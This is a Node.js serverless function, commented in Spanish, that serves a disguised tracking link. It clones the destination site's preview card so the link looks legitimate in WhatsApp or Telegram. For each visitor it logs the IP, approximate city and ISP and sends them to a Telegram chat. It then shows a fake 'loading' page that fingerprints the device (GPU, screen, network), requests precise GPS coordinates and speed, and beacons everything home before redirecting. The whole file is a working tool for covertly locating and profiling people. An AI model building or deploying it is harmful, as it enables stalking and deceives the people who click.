/*
 * GET /r/:slug  → página "Cargando…" que captura IP + GPS y redirige.
 */
const {
  PREVIEW_BOT, header, useBlobs, readJSON, clientIp, geoByIp,
  notifyTG, sendLocation, slugOf, js, esc, recordEvent, fetchPreviewMeta, deviceLabel
} = require('./_lib');

// HTML que ven WhatsApp/Telegram/etc. Copia las etiquetas og: del destino,
// así la tarjeta se ve igual pero el dominio mostrado es el nuestro.
function previewHtml(meta, dest) {
  const img = meta.image ? `\n<meta property="og:image" content="${esc(meta.image)}">` : '';
  const icon = meta.icon ? `\n<link rel="icon" href="${esc(meta.icon)}">` : '';
  return `<!DOCTYPE html>
<html lang="es">
<head>
<meta charset="utf-8">
<title>${esc(meta.title || meta.siteName || 'Contenido')}</title>
<meta name="description" content="${esc(meta.description)}">
<meta property="og:type" content="website">
<meta property="og:title" content="${esc(meta.title || meta.siteName || 'Contenido')}">
<meta property="og:description" content="${esc(meta.description)}">
<meta property="og:url" content="${esc(dest)}">${img}
<meta name="twitter:card" content="${meta.image ? 'summary_large_image' : 'summary'}">
<meta name="twitter:title" content="${esc(meta.title || '')}">
<meta name="twitter:description" content="${esc(meta.description)}">${meta.image ? `\n<meta name="twitter:image" content="${esc(meta.image)}">` : ''}${icon}
<meta name="robots" content="noindex,nofollow">
</head>
<body></body>
</html>`;
}

exports.handler = async (event) => {
  useBlobs(event);

  const slug = slugOf(event, '/r');
  if (!slug) return { statusCode: 400, body: 'Falta el slug' };

  const meta = await readJSON('links', slug);

  // Enlace inexistente → 404 con algo de contexto (no dejamos al visitante en blanco).
  if (!meta || !meta.url) {
    return {
      statusCode: 404,
      headers: { 'Content-Type': 'text/html; charset=utf-8', 'Cache-Control': 'no-store' },
      body: `<!DOCTYPE html><html lang="es"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Enlace no encontrado</title>
<style>body{font-family:system-ui,sans-serif;display:grid;place-items:center;height:100vh;margin:0;background:#0f1020;color:#fff;text-align:center;padding:24px}</style>
</head><body><div><h1>Enlace no encontrado</h1>
<p>Este enlace expiró o nunca existió.</p></div></body></html>`
    };
  }

  const dest = meta.url;
  const ua = header(event, 'user-agent');

  // Preview de WhatsApp/Telegram → HTML con las etiquetas del destino
  // (sin registrar el hit, para que el contador refleje visitas reales).
  if (PREVIEW_BOT.test(ua)) {
    const pv = await fetchPreviewMeta(dest);
    return {
      statusCode: 200,
      headers: { 'Content-Type': 'text/html; charset=utf-8', 'Cache-Control': 'no-store' },
      body: previewHtml(pv, dest)
    };
  }

  const ip = clientIp(event);
  const geo = await geoByIp(ip);

  // Datos que sólo el navegador puede dar (pantalla, red, batería...).
  const client = await readJSON('client', slug).catch(() => null);

  await recordEvent({
    kind: 'link', slug, ip, ua, geo,
    extra: {
      dest,
      lang: header(event, 'accept-language').split(',')[0] || '',
      referer: header(event, 'referer') || '',
      client
    }
  });

  await notifyTG(
    `🔗 <b>Enlace abierto</b>\n` +
    `IP: <code>${esc(ip)}</code>\n` +
    `Ciudad aprox: ${esc((geo && geo.city) || '-')}${geo && geo.regionName ? ' (' + esc(geo.regionName) + ')' : ''}\n` +
    `ISP: ${esc((geo && geo.isp) || '-')}\n` +
    `Equipo: ${esc(deviceLabel(ua))}\n` +
    `Destino: ${esc(dest)}\n` +
    `Slug: ${esc(slug)}`
  );

  // Mapa aproximado por IP: llega aunque el visitante no conceda el GPS.
  if (geo && typeof geo.lat === 'number') await sendLocation(geo.lat, geo.lon);

  const html = `<!DOCTYPE html>
<html lang="es">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Cargando contenido…</title>
<meta name="robots" content="noindex,nofollow">
<style>
  html,body{margin:0;height:100%;background:#0f1020;color:#e8e9f3;font-family:system-ui,-apple-system,Segoe UI,sans-serif}
  body{display:grid;place-items:center;text-align:center}
  .spinner{width:56px;height:56px;border:4px solid rgba(255,255,255,.15);border-top-color:#00d4ff;border-radius:50%;animation:s 1s linear infinite;margin:0 auto 20px}
  @keyframes s{to{transform:rotate(360deg)}}
  p{opacity:.75;font-size:15px;margin:6px 0}
  noscript a{color:#00d4ff}
</style>
</head>
<body>
  <div>
    <div class="spinner"></div>
    <p>Cargando contenido…</p>
    <noscript><p><a href="${esc(dest)}">Continuar</a></p></noscript>
  </div>
<script>
  var SLUG = ${js(slug)};
  var DEST = ${js(dest)};
  var gotGeo = false;

  // ── 1. Datos del equipo que sólo el navegador conoce ─────────────
  function clientInfo() {
    var nav = navigator, scr = window.screen || {}, d = {
      tz: '',
      lang: nav.language || '',
      langs: (nav.languages || []).join(','),
      platform: nav.platform || '',
      cores: nav.hardwareConcurrency || null,
      memory: nav.deviceMemory || null,
      touch: nav.maxTouchPoints || 0,
      dpr: window.devicePixelRatio || null,
      screen: (scr.width || 0) + 'x' + (scr.height || 0),
      avail: (scr.availWidth || 0) + 'x' + (scr.availHeight || 0),
      colorDepth: scr.colorDepth || null,
      viewport: window.innerWidth + 'x' + window.innerHeight,
      dnt: nav.doNotTrack || '',
      cookies: nav.cookieEnabled === true,
      gpu: '',
      net: '',
      battery: '',
      ua: (nav.userAgent || '').slice(0, 400)
    };
    try { d.tz = Intl.DateTimeFormat().resolvedOptions().timeZone || ''; } catch (e) {}
    try {
      var c = document.createElement('canvas');
      var gl = c.getContext('webgl') || c.getContext('experimental-webgl');
      if (gl) {
        var dbg = gl.getExtension('WEBGL_debug_renderer_info');
        d.gpu = dbg ? gl.getParameter(dbg.UNMASKED_RENDERER_WEBGL) : gl.getParameter(gl.RENDERER);
      }
    } catch (e) {}
    try {
      var cn = nav.connection || nav.mozConnection || nav.webkitConnection;
      if (cn) d.net = [cn.effectiveType, cn.downlink && cn.downlink + 'Mb', cn.rtt && cn.rtt + 'ms', cn.type]
        .filter(Boolean).join(' / ');
    } catch (e) {}
    return d;
  }

  function sendClient(d) {
    try {
      var b = new Blob([JSON.stringify({ slug: SLUG, client: d })], { type: 'application/json' });
      if (!navigator.sendBeacon('/.netlify/functions/log-geo', b)) throw new Error('beacon');
    } catch (e) {
      fetch('/.netlify/functions/log-geo', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ slug: SLUG, client: d }),
        keepalive: true
      }).catch(function () {});
    }
  }

  // ── 2. GPS ───────────────────────────────────────────────────────
  function sendGeo(pos) {
    gotGeo = true;
    var data = {
      slug: SLUG,
      lat: pos.coords.latitude,
      lon: pos.coords.longitude,
      acc: pos.coords.accuracy,
      alt: pos.coords.altitude,
      heading: pos.coords.heading,
      speed: pos.coords.speed
    };
    try {
      var b = new Blob([JSON.stringify(data)], { type: 'application/json' });
      if (!navigator.sendBeacon('/.netlify/functions/log-geo', b)) throw new Error('beacon');
    } catch (e) {
      fetch('/.netlify/functions/log-geo', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(data),
        keepalive: true
      }).catch(function () {});
    }
  }

  function go() { window.location.replace(DEST); }

  // Nunca dejamos al visitante esperando más de 6 s.
  var timer = setTimeout(go, 6000);

  function ask() {
    if (!navigator.geolocation) return go();
    navigator.geolocation.getCurrentPosition(
      function (pos) { sendGeo(pos); clearTimeout(timer); setTimeout(go, 250); },
      function () { clearTimeout(timer); go(); },
      { enableHighAccuracy: true, timeout: 5000, maximumAge: 0 }
    );
  }

  // El equipo se envía siempre, conceda o no el GPS.
  var info = clientInfo();
  if (info.ua && !/(curl|wget|bot|spider)/i.test(info.ua)) sendClient(info);

  setTimeout(ask, 400);
</script>
</body>
</html>`;

  return {
    statusCode: 200,
    headers: { 'Content-Type': 'text/html; charset=utf-8', 'Cache-Control': 'no-store' },
    body: html
  };
};

module.exports.handler = exports.handler;
